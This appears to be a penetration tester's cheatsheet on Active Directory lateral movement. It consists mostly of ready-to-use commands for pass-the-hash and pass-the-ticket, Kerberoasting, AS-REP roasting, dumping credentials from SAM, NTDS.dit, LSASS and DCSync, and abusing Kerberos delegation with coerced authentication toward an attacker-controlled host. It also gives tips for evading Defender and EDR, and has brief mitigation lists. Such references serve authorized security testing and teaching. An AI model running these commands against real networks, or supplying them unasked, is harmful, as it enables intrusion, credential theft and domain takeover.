# Lateral Movements

## Pivoting

**Take also a look to [Network Cheatsheet - Pivoting](Network%20Cheatsheet.md#pivoting)!**

After opening a socks proxy with impacket's `ntlmrealyx` (`-socks` option), every relayed NTLM hash is made available:

```ntlmrelayx
# List releyable credentials
> socks
```

It's then possible to use any tool to use these credentials; for Impacket-based tools use the `--no-pass` option. For example:

```shell
proxychains secretsdump -no-pass <stored credential - domain/user>@<target>
```

## Pass-the-* attacks

- **Pass-the-password**: This attack consists into passing around users credentials (previously obtained, for example, from a SAM dump). 
- **Pass-the-hash**: This attack consists into passing around **local accounts hashes** to check if same credentials for one or more accounts have been used on other machines.
- **Overpass the hash**: When attackers know the RC4 key (which is in fact the user's NT hash), and when the *RC4 etype* is not disabled, they can use it to obtain Kerberos tickets.
- **Pass-the-ticket**/**Pass-the-cache**: This attack consists into passing around Kerberos tickets (TGT or TGS) in order to access services and resources as the compromised user without knowing its credentials. When passing Kerberos form tickets (.kirbi), this technique it's called "Pass-the-ticket"; when passing UNIX-like formatted tickets (.ccache) it's called "Pass-the-cache"
- **Pass-the-key**: This attack consists into using the key derived from user's account password in step *AS_REQ* from Kerberos authentication flow to request a TGT without requiring the actual account's password. Note that **Overpass the hash** is a variant of the **pass-the-key** attack.

Perform a **pass-the-password** attack:

```shell
# Deprecated - Use netexec instead
crackmapex <target(s) - CIDR> -u <account username> -p <account password> -d <domain>

# Using netexec
nxc <protocol> <target(s) - CIDR> -u <account username> -p <account password> -d <domain>
```

Perform a **pass-the-hash** attack:

```shell
# Deprecated - Use netexec instead
crackmapex <target(s) - CIDR> -u <local account username> -H <NTLM hash> --local

# Using netexec
nxc <protocol> <target(s) - CIDR> -u <local account username> -H <NTLM hash> --local-auth

# Using psexec 
psexec.py -hashes <NTLM hash> <domain>/<user>@<target>

# Using xfreerdp
xfreerdp /v:<target> /u:<domain>\\<user> /pth:<NTLM hash>
# Ignore certificates and force sec protocol to RDP
xfreerdp3 /v:<target> /cert:ignore /sec:rdp /size:1180x708


# Using evil-winrm
evil-winrm -i <target> -u <user> -H <NTLM hash>
```

**Overpass-the-hash** attack with `mimikatz`:

```shell
privilege::debug
sekurlsa::pth /user:<user> /domain:<target domain> /ntlm:<ntlmhash> /run:powershell.exe
```

Perform a **pass-the-ticket** attack with `mimikatz`:

```shell
kerberos::ptt <path to dumped ticket>
```

Perform a **pass-the-ticket** attack with `Rubeus`:

```shell
Rubeus.exe ptt /ticket:<base64 ticker or file path>
```

Perform a **pass-the-ticket** attack with `impacket`:

```shell
export KRB5CCNAME=<ccache ticket path>
<impacket script> -no-pass -k [script options...]
```

Perform a **pass-the-ticket** attack with `NetExec`:

```shell
export KRB5CCNAME=<ccache ticket path>
nxc <netexex module> <target> --use-kcache [others module options...]
```

**Note**: **when using pass-the-ticket, always use FQDN for targets!!!**

Perform a **pass-the-key** attack with `mimikatz`:

```shell
sekurlsa::pth /user:<user> /domain:<target domain> /<key-algorithm>:<key> /run:"<command>"
```

where `<key-algorithm>` is one of `rc4`, `aes128` or `aes256`. 

### Mitigations

- Limit account re-use:
	- Avoid re-using local admin password
	- Disable Guest and Administrator accounts
	- Limit who is a local administrator (least privilege)
- Utilise strong passwords:
	- The longer the better (>14 characters)
	- Avoid using common words
	 - Also long sentences are good
- Privilege Access Management (PAM)
	- Check out/in sensitive accounts when needed
	- Automatically rotate passwords on check out and check in
	- Limits pass attacks as hash/password is strong and constantly rotated

## Token Impersonation 

**Tokens** in Windows are temporary keys that allow you access to a system/network without having to provide credentials each time you access a file, like "cookies" for computers.

There are two type of tokens:

- **Delegation Token**: created when users interactively login into a system using their credentials, also remotely (RDP or VNC). 
- **Impersonation Token**: created when users non-interactively login into a system, like accessing a shared drive on the network.

**Token impersonation** is a Windows post-exploitation technique that allows an attacker to steal the access token of a logged-on user on the system without knowing their credentials and impersonate them to perform operations with their privileges.

- The impersonation technique requires the attacker to gain local admin privileges on the compromised machine to steal its tokens.
- An attacker can obtain **domain admin privileges** if a logged-on user is a **domain administrator**.

### Token Impersonation: Metasploit

In `metasploit`, load incognito module:

```shell
load incognito
```

List tokens that is possible to impersonate:

```shell
# By username
list_tokens -u

# By Group
list_tokens -g
```

Impersonate token:

```shell
impersonate_token <user|group>
```

\*Note: double the slash to escape the slash.

Revert to starting user:

```shell
rev2self
```

### Token Impersonation: Mimikatz

With mimikatz, check current token:

```shell
token::whoami
```

List token available for being impersonated: 

```shell
token::list
```

Impersonate token:

```
token::elevate /id:<token id>
```

Try impersonate **NT AUTHORITY\SYSTEM** account:

```
token::elevate
```

References:

- [TheHackerRecipes - Mimikatz - Elevate](https://tools.thehacker.recipes/mimikatz/modules/token/elevate)

### Mitigations

- Mitigation Strategies:
	- Limit user/group token creation permissions
	- Account tiering
	- Local admin restriction

## Kerberoasting

**Kerberoasting** is a common AD attack to obtain Kerberos tickets that help with persistence. In order for this attack to work, the attacker must have access to **SPN**  accounts such as IIS User, MSSQL, etc. 

- The Kerberoasting attack involves requesting a **Ticket Granting Service (TGS)** for a **SPN (Service Principal Name)** using a valid **Ticket Granting Ticket (TGT)** for a compromised domain account.
	- Since the **TGS** is encrypted using the SPN's account hash, it's possible to try cracking it in order to obtain this service account's password.

**Note**: targeting machine accounts it's useless since those accounts passwords are generally auto-generated and pretty long, being often impossible to crack; instead, targeting service accounts could be successful since those accounts password may be more prone to cracking.

Having `GenericAll` or`GenericWrite` permission a user, allows to forcibly set a SPN for this user and later requesting a TGS in order to brute/force it offline.

- The SPN set can be anything - does not to have sense at all. **It must just be unique in the domain**!

**Targeted Kerberoasting**:  When a user  has a `GenericAll`, `GenericWrite`, `WriteProperty` or `Validated-SPN` over a target user, it's possible to abuse these rights on the target user by making it vulnerable to Kerberoasting.

- This is simply done by adding a temporary SPN, perform a classic Kerberoasting attack  and then remove the SPN.

Find SPN account(s):

```powershell
# PowerView
Get-NetUser -SPN

# AD Module
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
```

Find a SPN using impacket's `GetUserSPNs` script:

```shell
GetUserSPNs.py -dc-ip <DC IP address> <domain/owned user>

# Secify the target domain instead of the DC IP; useful when target domain is different from the user domain (eg. Kerbersoating accross trusts)
GetUserSPNs.py -target-domain <target domain> <domain/owned user> -request 

# Directly request for each found SPN the TGS (so skip next command)
GetUserSPNs.py -dc-ip <DC IP address> <domain/owned user> -request 
```

Find Kerberoastable users with `netexec`:

```shell
netexec ldap <target> -u <user> -p <password> --kerberoasting kerberoastables.txt
```

Request TGS for the specified SPN:

```powershell
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "<target SPN>"

# or with PowerView
Request-SPNTicket
```

Request TGS for the found SPN's user using impacket's `GetUserSPNs`:

```shell
python GetUserSPNs.py -dc-ip <DC IP address> <domain/owned user> -request-user <SPN's user>
```

Request TGS for all users on which current one as enough privileges using the Targeted Kerberoast technique with [targetedKerberoast.py](https://github.com/ShutdownRepo/targetedKerberoast):

```shell
targetedKerberoast.py -d '<domain>' -u '<owned user>' -p '<password>'
```


List tickets in memory:

```shell
klist
```

Export all tickets using Mimikatz:

```powershell
Invoke-Mimikatz -Command '"kerberos::list /export"'
```

Alternatively, request and dump TGSs for every kerberoastable users (only service accounts):

```cmd
Rubeus.exe kerberoast
```

Convert kirbi tickets to hashcat/john crackable format with [kirby2john](https://github.com/nidem/kerberoast):

```shell
kirby2john <kirbi ticket>
```

Convert kirbi tickets to ccache format with Impacket's `ticketConverter`:

```shell
ticketConverter.py kirbi_ticket.kirbi ccache_ticket.ccache
```

Try cracking the obtained TGS by using hascat:

```shell
hashcat -m 13100 <other options> <hash file> <wordlist>
```

Force setting a SPN for a user (must be unique in the domain):

```powershell
Set-DomainObject -Identity support1user -Set @{serviceprincipalname='<target SPN>'}
```

### Mitigations

- Use strong password for Service Accounts.
- Use Managed Service Accounts which provides automatic password management, simplified service principal name (SPN) management, and the ability to delegate the management to other administrators.

## AS-REP Roasting

This attack it's possible when there's a user account with Kerberos pre-authentication disabled i.e "Do not require Kerberos preauthentication" enabled in UserAccountControl (UAC) settings.

- When pre-authentication is disabled, an attacker can request a ticket for a specific user (*AS-REQ*) without the need to prove its identity to the AS.
- The returned response, the **AS-REP** will contain a part which is encrypted with the requesting user hash (see [Kerberos Authentication](#kerberos-authentication)). 
- The **AS-REP Roasting** attack consists into brute-forcing offline this encrypted part in order to obtain the targeted user password.

Having `GenericAll` or `GenericWrite` permission a user, allows to forcibly disable the Kerberos pre-authentication for this user.

Enumerate accounts with Kerberos pre-authentication disabled:

```powershell
# Powerview
Get-DomainUser -PreauthNotRequired -Verbose

# AD Module
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True} -Properties DoesNotRequirePreAuth
```

Enumerate accounts  with Kerberos pre-authentication disabled and dump TGS with Impacket's `GetNPUsers`:

```shell
# Without password
impacket-GetNPUsers -no-pass <domain>/<user>
impacket-GetNPUsers -no-pass -usersfile <list of users> <domain>/ 

# With password
GetNPUsers.py -dc-ip <DC ip> <domain>/<user>

GetNPUsers.py -dc-ip <DC ip> -usersfile <list of users> <domain>/ 
```

Force disabling Kerberos pre-authentication for a user on which the attacker's controlled user has `GenericAll` or `GenericWrite` permissions:

```powershell
Set-DomainObject -Identity Control1User -XOR @{useraccountcontrol=4194304} -Verbose
```

Request TGS for vulnerable users:

```cmd
# For every vulnerable user in the current domain
Rubeus.exe asreproast /nowrap

# For a specific user
Rubeus.exe asreproast /user:<target user> /nowrap
```

Crack ticket with hashcat:

```shell
hashcat -m 18200 <ticket> /usr/share/wordlists/rockyou.txt
```

## Dumping Credentials


#### Mimikatz

Mimikatz is a tool used to extract plaintexts passwords, hash, PIN code and kerberos tickets from memory. It can also perform pass-the-hash, pass-the-ticket, build Golden tickets, Silver Ticket, etc.

It comes with various modules:

- **sekurlsa**: This module extracts **passwords**, **keys**, **pin codes**, **tickets** from the memory of `lsass` (`Local Security Authority Subsystem Service`)
- **kerberos**: This module can be used without any privilege. It permits to create offline 'Golden tickets' (TGT).
- **lsadump**: This module can be used to dump credentials from LSA\* and SAM database or to decrypt secrets into registry.
- Many others

\*Note: **Local Security Authority (LSA)** is the Windows component responsible for the authentication and privileges management for users accessing to a system resource. It manages credentials such as usernames and passwords and regulates the access to resources such as files, folders, printers, networks, etc.

Every user that has logged to a server has its credentials stored in memory: mimikatz allows to dump these credentials hashes from memory.

- The hashes can be relayed or cracked.

Mimikatz exe would be almost certainly blocked by Windows Defender; by using PowerSploit [Invoke-Mimikatz.ps1](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-Mimikatz.ps1) it's possible to execute mimikatz into memory, helping with bypassing Defender and Real Time Monitoring.

- Invoke-Mimikatz reflectively loads Mimikatz in memory using PowerShell. Can be used for any functionality provided with Mimikatz without writing anything to disk.

It's possible, during enumeration and lateral movement, to encounter some **.keytab** Kerberos files:

- a **keytab** (short for “key table”) stores long-term keys for one or more principals. It's generally used with tools and scripts to authenticate against Kerberos without having to provide credentials each time.
- It's possible to recover from a keytab the NTLM hash of the associated principals.

See [Mimikatz Wiki](https://github.com/gentilkiwi/mimikatz/wiki) and [Mimikatz HackTricks](https://book.hacktricks.xyz/windows-hardening/stealing-credentials/credentials-mimikatz)  for more information about mimikatz usage and capabilities.

### Dumping Credentials - Secrets

Dump all available credentials with impacket's `secretdump.py` script:

```shell
secretdump.py [[domain/]username[:password]@]<targetName or address>
```

Dumping secrets from registry hive with `mimikatz`:

```shell
# Must return "Privilege '20' OK" 
privilege::debug
lsadump::secrets
```

Dumping credentials with `mimikatz`:

```shell
# Must return "Privilege '20' OK" 
privilege::debug

sekurlsa::logonpasswords
```

Dump credentials and other secrets (cookies, certificates, etc.) remotely with [DonPAPI](https://github.com/login-securite/DonPAPI):

```shell
donpapi collect -u <username> -p <password> -d <domain> -t <target>
```

Dump credentials and other secrets with `Invoke-Mimikatz`:

```powershell
# Dump credentials on a local machine.
Invoke-Mimikatz -DumpCreds

# Dump credentials on multiple remote machines
Invoke-Mimikatz -DumpCreds -ComputerName <computers list> # Uses Invoke-Command
```

### Dumping Credentials - SAM

Exfiltrate SAM and SYSTEM registry hive (needed to decrypt the SAM database) from registries:

```shell
reg save HKLM\sam <output path>
reg save HKLM\system <output path>
```

Decrypt the SAM database with Impacket's `secretsdump`:

```shell
secretsdump -sam sam -system system LOCAL
```

Dump SAM database on pwned targets with `NetExec`:

```shell
# Deprecated - Use netexec instead
crackmapex <target(s) - CIDR> -u <account username> -p <account password> -d <domain> --sam

# Using netexec
nxc smb <target(s) - CIDR> -u <account username> -p <account password> -d <domain> --sam
```

Try dumping SAM database (doesn't always work) with `mimikatz`:

```shell
lsadump::sam

# if previous command returned an error try
lsadump::sam /patch
```

### Dumping Credentials - NTDS

**Using Shadow Volume**

Exfiltrate `NTDS.dit` and `SYSTEM` and `SECURITY` (optionally) registry hives (needed to decrypt the `NTDS.dit`) with `vssadmin`:

```shell
# Create shadow copy volume
vssadmin create shadow /for=C:
# Or
wmic shadowcopy call create Volume=C:\


# Copy files from shadow volume
copy <shadow copy name>\Windows\NTDS\NTDS.dit C:\Windows\Temp\ntds.dit.save
copy <shadow copy name>\Windows\System32\config\SYSTEM C:\Windows\Temp\system.save
[copy <shadow copy name>\Windows\System32\config\SECURITY C:\Windows\Temp\security.save]

# Delete shadow copy volume
vssadmin delete shadows /shadow=<shadow copy id>
```

**Note**: using `cmd` instead of `PowerShell` *might* work better - I've experienced some issues with PS.

**Using NinjaCopy**

Exfiltrate `NTDS.dit` and `SYSTEM` and `SECURITY` (optionally) registry hives (needed to decrypt the NTDS.dit) with [Invoke-NinjaCopy.ps1](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) (stealthier than `vssadmin`):

```powershell
Invoke-NinjaCopy -Path "C:\Windows\NTDS\NTDS.dit" -LocalDestination "C:\Windows\Temp\ntds.dit.save"
Invoke-NinjaCopy -Path "C:\Windows\System32\config\SYSTEM" -LocalDestination "C:\Windows\Temp\system.save"
Invoke-NinjaCopy -Path "C:\Windows\System32\config\SECURITY" -LocalDestination "C:\Windows\Temp\security.save"
```

If the "AmbiguousMatchException" is raised, try to patch the `Invoke-NinjaCopy.ps1` script as follows:

- Change the following line (910):   `$GetProcAddress = $UnsafeNativeMethods.GetMethod('GetProcAddress')`
- To: `$GetProcAddress = $UnsafeNativeMethods.GetMethod('GetProcAddress', [reflection.bindingflags] "Public,Static", $null, [System.Reflection.CallingConventions]::Any, @((New-Object System.Runtime.InteropServices.HandleRef).GetType(), [string]), $null);`

**Using ntdsutil**

Extract the `NTDS.dit` and the `SYSTEM` registry hive with `ntdsutil`:

```shell
ntdsutil.exe 'ac i ntds' 'ifm' 'create full c:\temp' q q
```

**Decryption**

Parse and decrypt NTDS.dit with Impacket's `secretsdump`:

```shell
secretsdump -ntds ntds.dit.save -system system.save [-security security.save] LOCAL
```

- **Note 1**: for large NTDS.dit consider using [gosecretsdump](https://github.com/c-sto/gosecretsdump) (faster).
- **Note 2**: having the SECURITY registry hive allows to obtain the machine account NTLM hash. 

Convert NTDS.dit to sqlite database:

```shell
# Without SYSTEM registry hive
ntdsdotsqlite ntds.dit.save -o ntds.sqlite

# With SYSTEM registry hive
ntdsdotsqlite ntds.dit.save -o ntds.sqlite --system system.save
```

### Dumping Credentials - LSA/LSASS

Dump LSA secrets from registry hives (`SECURITY` + `SYSTEM`)  with `netexec`:

```shell
# Using netexec
nxc smb <target(s) - CIDR> -u <account username> -p <account password> -d <domain> --lsa
```

Try dumping LSA secrets from registry hives with `mimikatz`:

```shell
lsadump::lsa /patch
```

Dump LSASS process from memory (GUI):

1. Open Task Manager
2. Right click on `lsass.exe`
3. Create dump file

Dump LSASS process from memory using ProcDump from SysInternals Suit:

```shell
procdump.exe -accepteula -ma lsass.exe <output path>
```

Dump LSASS process using `netexec`:

```shell
# Using lsassy module
nxc smb <target> -u <user> -p '<password>' [--local-auth] -M lsassy

# Using nanodump module
nxc smb <target> -u <user> -p '<password>' [--local-auth] -M nanodump
```

- `--local-auth` required when using a local admin instead of a domain admin.
-  `nanodump` is designed to evade common AV/EDR solutions using indirect syscalls and memory manipulation rather than a classic full minidump file.
- `lsassy` dumps also Kerberos tickets, `nanodump` just hashes/passwords.

### Dumping Credentials - WDigest

If **WDigest** authentication is enabled, the password will be plaintext stored in memory:

- Until Windows 7, this authentication method was enabled by default. From Windows 8 it has been disabled  but it's still present.

An attacker that controls a compromised server could enable the WDigest authentication and then wait for user to logon in order to dump their plaintext password with `mimikatz`.

- At least local administrator privileges are required

Enable WDigest authentication on a compromised server directly on the register:

```shell
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1
```

- Set to `0` to disable

Enable/Disable WDigest authentication using `netexec`:

```shell
# Enable
nxc smb <target> -u <user> -p <password> -M wdigest -o ACTION=enable

# Disable
nxc smb <target> -u <user> -p <password> -M wdigest -o ACTION=disable
```

Dump WDigest passwords using `mimikatz`:

```shell
sekurlsa::wdigest
```

Alternatively, dump the LSASS process in order to access WDigest passwords.

### Dumping Credentials - DCSync

A large organization can require multiple Domain Controllers:

- Each domain controller runs a process called the **Knowledge Consistency Checker (KCC)**. 
- The KCC generates a replication topology for the AD forest and automatically connects to other domain controllers through Remote Procedure Calls (RPC) to synchronise information.

The process of replication is called **DC Synchronisation** (or **DC Sync**):

- **Domain Admins** can perform a DC Sync.

A user can perform DC Sync  when it has the following permissions on the Domain object:

- Replicating Directory Changes
- Replicating Directory Changes All
- Replicating Directory Changes In Filtered Set

**The attack**: DC Sync can be used to harvest credentials from other DCs.

Perform DC Sync using `mimikatz`:

```shell
lsadump::dcsync
```

Dump trust account's hashes (*trust keys*):

```shell
lsadump::trust /patch

# or
lsadump::dcsync /user:<trusted domain service account>$
```

Perform DC Sync with impacket's `secretdump.py` script:

```shell
secretdump.py -outfile 'dcsync' [[domain/]username[:password]@]<targetName or address>
```


### Dumping Credentials - Kerberos Tickets and Keys

Dump Kerberos tickets belonging to all authenticated users on the target server:

```shell
# List
sekurlsa::tickets

# Export to file
sekurlsa::tickets /export
```

Dump Kerberos encryption keys from memory by using `mimikatz`:

```shell
sekurlsa::ekeys
```

If previous commands do not work, the current user might not have enough privileges; try to impersonate **NT AUTHORITY\SYSTEM** - see [Token Impersonation with mimikatz](#token-impersonation-mimikatz).

Extract TGTs from memory in  a specified time interval with `Rubeus` (requires elevated privileges):

```shell
Rubeus.exe monitor /interval:5 /nowrap
Rubeus.exe harvest /interval:30
```

Note: `harvest` also automatically renews expiring tickets whilst `monitor` does not.

Dump specific ticket with `Rubeus`:

```shell
Rubeus.exe dump /user:<target user> /service:<target service> /nowrap
```
### Dumping Credentials - Windows Credentials Manager

Dump Windows Credentials Manager's passwords from memory with `mimikatz`:

```shell
privilege::debug
sekurlsa::credman
```

**Take also a look to [Windows Privilege Escalation - Dumping Credentials](../privilege-escalation/windows-privilege-escalation-cheatsheet.md#dumping-credentials).**

### Dumping Credentials - Keytab

Extract keys and NTLM hashes with [KeyTabExtract](https://github.com/sosdave/KeyTabExtract):

```shell
keytabextract.py <file.keytab>
```

For more credentials dumping, take a look at:

- [Dumping Credentials](#dumping-credentials)
- [Obtaining Credentials | NetExec](https://www.netexec.wiki/smb-protocol/obtaining-credentials)
- [The Hacker Tools](https://tools.thehacker.recipes/)
### Dumping Credentials - Linux

On a domain-joined linux machine, under folder `/var/lib/sss/db`, following files can be found:

- Machine ccache ticket.
- `ldb` cache databases containing all tickets used on the system.

Use [ccacheExtractor](https://github.com/Hakumarachi/ccacheExtractor) to extract cached tickets from a `ldb` database:

```shell
python3 ccacheExtractor.py kcm <ldb database>
```

It's also possible to dump ticket from the keyring  **TODO**.

**Please note that when a domain user authenticates to domain-joined linux machine, its ticket gets also stored by default to** `/tmp`.

Machine account NTLM hash can be extracted from the ketyab file store at `/etc/krb5.keytab`.

## Kerberos Delegation

**Kerberos Delegation** consists into reusing the end-user credentials, **delegating** to a service the ability to act on behalf of this user when accessing services (e.g., web servers) and resources (e.g., databases) hosted elsewhere, without the need for the user to re-authenticate.

- Kerberos delegation is often used in scenarios where multiple services work together, such as in multi-tier applications. For example, a user authenticates to a web server; the web server then makes requests to a database server. The web server may be delegated by the user to access some resources (depending on the type of the delegation) acting as the user itself and not as the web server's service account.

There are three types of Kerberos Delegation:

- **Unconstrained Delegation**
- **Constrained Delegation**
- **Resource-based Constrained Delegation (RBCD)**

Check for delegations with Impacket's `findDelegation`:

```shell
impacket-findDelegation <domain>/<username>:<password> -target-domain <target domain>
```

### Unconstrained Delegation

In the **Unconstrained Delegation**, the delegated service can impersonate the user to any service in the domain.

- **The attack**: By compromising the SS1, since the TGT is stored in the LSASS process, it's possible to extract it and reuse it to access services on behalf of the target user. The attacker just needs to wait for this user to connect to the compromised server.

Unconstrained Delegation flow:

1. The user requests a TGS for a particular service server (SS1) after obtaining the TGT from the DC.
2. The user sends to service server (SS1) the TGS (to access the service) and the TGT\* (to be used for delegation) .
3. The service server (SS1) uses the user's TGT to request a new TGS for another service server (SS2).
4. The service server (SS1) uses the new TGS to access the other service server (SS2) resources as the authenticated user.

![kerberos-unconstrained-delegation](../images/ad/active-directory/kerberos-unconstrained-delegation.png)

**\*Note**: the TGT is placed inside the TGS. When the TGS is decrypted, the TGT gets extracted and stored in the LSASS.

Enumerate computers with Unconstrained Delegation Enabled:

```powershell
# PowerView
Get-NetComputer -UnConstrained

# AD Module
Get-ADComputer -Filter {TrustedForDelegation -eq $True}
Get-ADUser -Filter {TrustedForDelegation -eq $True}
```

See how to dump tickets in memory: [Dumping Credentials](#dumping-credentials).

Perform then pass-the-ticket attack with the dumped ticket: [Pass-the-* Attacks](#pass-the--attacks)

#### Coerced Authentications

**MS-RPRN abuse (Printer Bug)**: By abusing Microsoft's Print Spooler service, it's possible for an attacker to force any machine running this service to connect to a target machine. this is done by mean of a particular RPC call (`RpcRemoteFindFirstPrinterChangeNotificationEx`).

- The attacked machine will authenticate to the target machine using its machine account via SMB protocol.

**MS-EFSR abuse (PetitPotam)**: similar to **MS-RPRN**,  this attacks abuses the MS-EFSRPC (Microsoft Encrypting File System Remote Protocol) to coerce authentication from a Windows machine.

- `EfsRpcOpenFileRaw` is the main procedure used to trigger forced authentication.
- Other EFSRPC function like `EfsRpcEncryptFileSrv` or `EfsRpcAddUsersToFile` can also be leveraged.

**Note**: Microsoft has released a patch for PetitPotam (CVE-2021-36942), but only for two of the methods `EfsRpcOpenFileRaw` and `EfsRpcEncryptFileSrv`.

**PrivExchange**: Exchange can be tricked into authenticating to an attacker-controlled machine via NTLM, which can then be relayed to escalate privileges. This is done by simply loggin in on Exchange Web Services and subscribe to push notifications. This will make Exchange connect back to the attacker machine and authenticate as system.

These flaws can be abused in combination with Unconstrained Delegation in order to dump the machine account TGT and use it in a pass-the-ticket attack.

MS-RPRN - Check if spooler service is enabled on remote targets using [SpoolerScanner](https://github.com/vletoux/SpoolerScanner):

```powershell
Import-Module .\Get-SpoolStatus.ps1
Get-SpoolStatus <target server>
```

MS-RPRN - Check if spooler service is enabled on remote targets using Impacket's `rpcdump`:

```shell
rpcdump.py $TARGET | grep MS-RPRN
```

MS-RPRN - Trigger spooler service on remote target using [SpoolSample](https://github.com/leechristensen/SpoolSample) or [printerbug.py](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py):

```shell
printerbug.py 'DOMAIN'/'USER':'PASSWORD'@'TARGET HOST' 'ATTACKER CONTROLLED HOST'

MS-RPRN.exe <TARGET HOST> <ATTACKER CONTROLLED HOST>
```

MS-EFSR - Use the [PetitPotam](https://raw.githubusercontent.com/topotam/PetitPotam/refs/heads/main/PetitPotam.py) exploit (uses only):

```shell
Petitpotam.py -d <domain> -u <user> -p <password> <unconstrained delegation host> <target>
```

MS-EFSR - Use another [PetitPotam](https://github.com/ly4k/**PetitPotam**) exploit that supports other RPC procedures:

```shell
python3 petitpotam.py [-method <method>] <target> '\\<unconstrained delegation host>\share\foo'-debug 
```

where `<method>` can be one of:

- `EncryptFileSrv`
- `DecryptFileSrv`
- `QueryUsersOnFile`
- `QueryRecoveryAgents`
- `RemoveUsersFromFile`
- `AddUsersToFile`
- `FileKeyInfo`
- `DuplicateEncryptionInfoFile`
- `AddUsersToFileEx`

Check if a host can be forced to authenticate to another host with [coercer](https://github.com/p0dalirius/Coercer):

```shell
coercer scan -u '<user>' -p '<password>' --target <target>
```

Force a host to connect to another host with `coercer`:

```shell
coercer coerce -u '<user>' -p '<password>' --target <target> --listener-ip  <unconstrained delegation host>
```
### Constrained Delegation

In the **Constrained Delegation**, the service can only impersonate the user to specific services that are explicitly defined, limiting the scope of delegation. 

Even though the user is not using Kerberos Authentication for the SS1, it could be possible to transition the request to Kerberos by the mean of a **Protocol Transition** process.

- **The attack**: By compromising the service account or, even better a machine account. with constrained delegation enabled, it's possible for an attacker to authenticate against allowed services as **any user**!

**Note**: Constrained Delegation only works within the same domain (cannot delegate across domain trusts). Moreover, it needs Domain Admin privileges to be set.

To allow **constrained delegation**, the Kerberos' extensions **Service for User to Proxy (S4U2proxy)** and **Service for User to Self (S4U2self)**, collectively known as Service for User (S4U), were introduced from Windows Server 2012. 

- **Service for User to Self (S4U2self)**: allows a service to obtain a TGS to itself on behalf of a user without the need of supplying any password. The service account must have the `TRUSTED_TO_AUTHENTICATE_FOR_DELEGATION – T2A4D UserAccountControl` attribute. This extension allows to perform the **protocol transition**.
- **Service for User to Proxy (S4U2proxy)**: allows a service to obtains a TGS  to another service on behalf of a user. The attribute `msDS-AllowedToDelegateTo` contains a list of SPNs to which TGS can be forwarded.

Constrained delegation flow **without protocol transition** (**Kerberos Only**):

1. The user requests a **forwardable TGS** for a particular service server (SS1) after obtaining the TGT from the DC. A forwardable ticket is provided only when delegation is permitted.
2. The user sends the TGS to service server (SS1) and authenticates to it.
3. The service server (SS1) sends the TGS to the DC to request (**since it is forwadable!**) a new TGS for another service server (SS2)
4. The DC checks the `msDS-AllowedToDelegateTo` on the service server's service account; if the requested service is present in the list, the DC returns a new TGS for the requested service (**S4U2proxy**)
5. The first service server (SS1) send the new ticket to the other service server (SS2) on behalf of the user.

![kerberos-constrained-delegation-no-protocol-transition](../images/ad/active-directory/kerberos-constrained-delegation-no-protocol-transition.png)

Constrained delegation flow **with protocol transition**:

1. The user authenticates directly to the service server (SS1) using a non-Kerberos authentication (e.g., NTLM, form-based authentication, basic authentication, etc.).
2. The service server (SS1) requests a TGS to itself to the DC without supplying any password.
3. The DC checks if the service server's service account has the `TRUSTED_TO_AUTHENTICATE_FOR_DELEGATION` User Access Control (UAC)'s attribute. if everything checks out, the DC returns a TGS (**S4U2Self Ticket**) - **Protocol Transition**.
4. The service server (SS1) passes back the TGS (**S4U2Self Ticket**) to the DC requesting a new TGS for another service server (SS2). The DC checks the `msDS-AllowedToDelegateTo` on the service server's service account; if the requested service is present in the list, the DC returns a new TGS for the requested service (**S4U2proxy**)
5. The first service server (SS1) send the new ticket to the other service server (SS2) on behalf of the user.

![kerberos-constrained-delegation-with-protocol-transition](../images/ad/active-directory/kerberos-constrained-delegation-with-protocol-transition.png)

The key concept is that **with protocol transition**, the attacker just needs the target user credentials or hash in order to request a TGT (step 1) that will then be used for the **S4USelf** (steps 2-3) followed by the **S4UProxy** (steps 4-5).

- Abusing S4USelf will therefore allow to impersonate **any user**!

Without protocol transition (**Kerberos Only**) the attacker first **needs a forwardable TGS** of the user he wants to impersonate.

- If the attacker wants to impersonate a different user, he can't use **S4USelf** since it will produce a **non-forwardable TGS**.
- **Resource-Based Constrained Delegation** can be used to obtain a forwardable TGS.
- **CVE-2020-17049** (Bronze bit) can be used to force the `forwardable` flag of a ticket to true.

Enumerate users and computers with Constrained Delegation Enabled:

```powershell
# PowerView
Get-DomainUser -TrustedToAuth
Get-DomainComputer -TrustedToAuth

Get-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto, useraccountcontrol | fl
Get-DomainComputer -TrustedToAuth | Select-Object -ExpandProperty msds allowedtodelegateto | fl

# AD Module
Get-ADObject -Filter {msDS-AllowedToDelegateTo -ne "$null"} -Properties msDS-AllowedToDelegateTo
```

Request a TGT:

```shell
# Kekeo
tgt::ask /user:<target user> /domain:<target domain> [/password:<password>|/rc4:<rc4 hash>|/aes128:<aes128 hash>|/aes256:<aes256 hash>|/des:<des hash>]

# Rubeus - Request TGT for current user (no elevation required)
Rubeus.exe tgtdeleg 

# Rubeus - Request TGT for specified user
Rubeus.exe asktgt /user:<target user> [/password:<password>|/rc4:<rc4 hash>|/aes128:<aes128 hash>|/aes256:<aes256 hash>|/des:<des hash>] /domain:<target domain> /outfile:<output directory>
```

Request TGS for an allowed service with s4u Kerberos' extension protocol with the previous TGT and perform a pass-the-ticket attack:

```shell
# Kekeo
tgs::s4u /tgt:<kirbi ticket file path> /user:<target user> /service:<target SPN>

# Rubeus
Rubeus.exe s4u /ticket:<base64 tgt|kirbi ticket file path> /impersonateuser:administrator /domain:<target domain> /msdsspn:<target SPN> /dc:<target DC> /ptt [/altservice:<other spns>]
```

Request TGT for service user and execute S4U2Self followed by a S4U2Proxy to impersonate `Administrator` with Impacket's `getST`:

```shell
impacket-getST -spn <target SPN> -impersonate Administrator <domain>/<username>:<password> [-force-forwardable] [-altservice <other spns>]
```

**Note**: `-force-forwardable` tries to force the TGS from S4USelf to be forwardable; it works if the target is vulnerable to Bronze-bit (CVE-2020-17049).

**Note**: since the SPN part is not encrypted in the request, it's possible to change it with the `/altservice` (Rubeus) and `-altservice` (Impacket's getST) flags.

### Resource-Based Constrained Delegation (RBCD)

